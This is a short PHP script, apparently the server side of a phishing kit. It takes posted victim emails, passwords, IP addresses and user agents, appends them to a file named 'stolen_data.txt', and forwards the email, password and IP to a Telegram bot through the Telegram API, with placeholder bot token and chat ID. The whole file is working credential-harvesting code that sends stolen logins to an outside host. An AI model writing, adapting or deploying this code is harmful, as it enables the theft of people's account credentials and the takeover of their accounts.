<?php
$data = json_decode(file_get_contents('php://input'), true);
$log = "Email: " . $data['email'] . "\nPassword: " . $data['password'] . "\nIP: " . $data['ip'] . "\nUser Agent: " . $data['userAgent'] . "\nTimestamp: " . $data['timestamp'] . "\n---\n";
file_put_contents('stolen_data.txt', $log, FILE_APPEND);

// Kirim ke Telegram Bot (optional)
$botToken = 'YOUR_BOT_TOKEN';
$chatId = 'YOUR_CHAT_ID';
$message = urlencode("📧 NEW PHISHING HIT\nEmail: " . $data['email'] . "\nPassword: " . $data['password'] . "\nIP: " . $data['ip']);
file_get_contents("https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=$message");
?>